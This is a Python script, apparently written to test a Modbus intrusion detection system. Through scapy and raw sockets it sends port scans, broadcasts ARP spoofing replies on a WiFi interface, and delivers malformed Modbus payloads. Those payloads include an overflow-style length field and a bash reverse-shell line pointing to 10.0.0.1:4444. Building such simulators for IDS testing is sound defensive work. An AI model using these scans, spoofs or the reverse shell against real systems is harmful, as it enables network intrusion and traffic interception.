import time
import socket
import sys
import logging
from scapy.all import IP, TCP, ARP, Ether, send, sendp, RandShort
import os

# Configuration
TARGET_IP = "127.0.0.1"
TARGET_PORT = 502
INTERFACE = "lo"

def simulate_port_scan():
    """
    Simulates a Port Scan by sending TCP packets with highly anomalous flag 
    combinations (FIN, NULL, XMAS) to a range of ports. ML models often 
    recognize these specific flag anomalies as Port Scanning.
    """
    print(f"\n[*] Starting Port Scan simulation against {TARGET_IP}...")
    
    # Different types of classic port scans
    scan_types = [
        ("SYN Scan", "S"),
        ("FIN Scan", "F"),
        ("XMAS Scan", "FPU"),
        ("NULL Scan", "")
    ]
    
    for scan_name, flag in scan_types:
        print(f"\n    -> Launching {scan_name} (Flags: '{flag}')...")
        try:
            # Scan a few ports
            for port in range(500, 505):
                ip_layer = IP(dst=TARGET_IP)
                tcp_layer = TCP(sport=RandShort(), dport=port, flags=flag)
                packet = ip_layer / tcp_layer
                
                send(packet, iface=INTERFACE, verbose=False)
                print(f"       Sent {scan_name} packet to port {port}")
                time.sleep(0.2)
        except Exception as e:
            print(f"[!] Error during {scan_name}: {e}")
            
    print("\n[+] Port Scan simulation complete.")

def simulate_mitm():
    """
    Simulates a Man-In-The-Middle (MITM) attack via ARP Spoofing.
    We broadcast malicious ARP "is-at" replies.
    """
    # Send on primary WiFi interface. Loopback drops layer 2 ARP frames!
    mitm_iface = "wlp0s20f3" 
    print(f"\n[*] Starting MITM (ARP Spoofing) simulation on interface {mitm_iface}...")
    try:
        # op=2 is ARP Reply (is-at)
        # We claim that the TARGET_IP is at our fake MAC address
        fake_mac = "00:11:22:33:44:55"
        arp_packet = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(op=2, pdst=TARGET_IP, psrc=TARGET_IP, hwsrc=fake_mac)
        
        for i in range(10):
            sendp(arp_packet, iface=mitm_iface, verbose=False)
            print(f"    -> Broadcasted malicious ARP Reply {i+1}/10")
            time.sleep(0.2)
        print("[+] MITM simulation complete.")
    except Exception as e:
        print(f"[!] Error during MITM simulation: {e}")

def simulate_backdoor():
    """
    Simulates a Backdoor attack by sending anomalous, unrecognized 
    Modbus payloads directly to the server. We will try 3 different
    signatures to trigger the model's Backdoor classification.
    """
    print(f"\n[*] Starting Backdoor simulation against {TARGET_IP}:{TARGET_PORT}...")
    
    # Payload 1: Unusual function code and transaction ID
    payload_1 = b"\x99\x99\x00\x00\x00\x06\xff\x5a\xde\xad\xbe\xef"
    
    # Payload 2: Extremely large length in MBAP header (buffer overflow attempt)
    # Length is 0xFFFA (65530), followed by lots of junk
    payload_2 = b"\x11\x22\x00\x00\xff\xfa\x01\x03" + (b"\x90" * 250)
    
    # Payload 3: Raw TCP shell commands (Not Modbus at all)
    payload_3 = b"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n"
    
    payloads = [
        ("Unknown Function Code", payload_1),
        ("Massive Payload Length", payload_2),
        ("Raw TCP Reverse Shell", payload_3)
    ]
    
    for name, payload in payloads:
        try:
            print(f"\n    -> Trying Signature: {name}")
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2)
            s.connect((TARGET_IP, TARGET_PORT))
            
            for i in range(3):
                s.send(payload)
                print(f"       Sent payload {i+1}/3")
                time.sleep(0.5)
                
            s.close()
        except Exception as e:
            print(f"       [!] Error: {e}")
            
    print("\n[+] Backdoor simulation complete. Check IDS output.")

def main():
    if os.geteuid() != 0:
        print("[!] This script requires root privileges to send raw packets (scapy).")
        print("    Please run with: sudo python3 simulate_attacks.py")
        sys.exit(1)
        
    while True:
        print("\n" + "="*40)
        print(" Modbus IDS Attack Simulator")
        print("="*40)
        print("1. Simulate Port Scanning")
        print("2. Simulate MITM (ARP Spoofing)")
        print("3. Simulate Backdoor (Malformed Modbus)")
        print("4. Exit")
        
        choice = input("\nSelect an attack to simulate (1-4): ")
        
        if choice == '1':
            simulate_port_scan()
        elif choice == '2':
            simulate_mitm()
        elif choice == '3':
            simulate_backdoor()
        elif choice == '4':
            print("Exiting...")
            break
        else:
            print("[!] Invalid choice. Try again.")

if __name__ == "__main__":
    # Scapy can be noisy with warnings, suppress them
    logging.getLogger("scapy.runtime").setLevel(logging.ERROR)
    main()
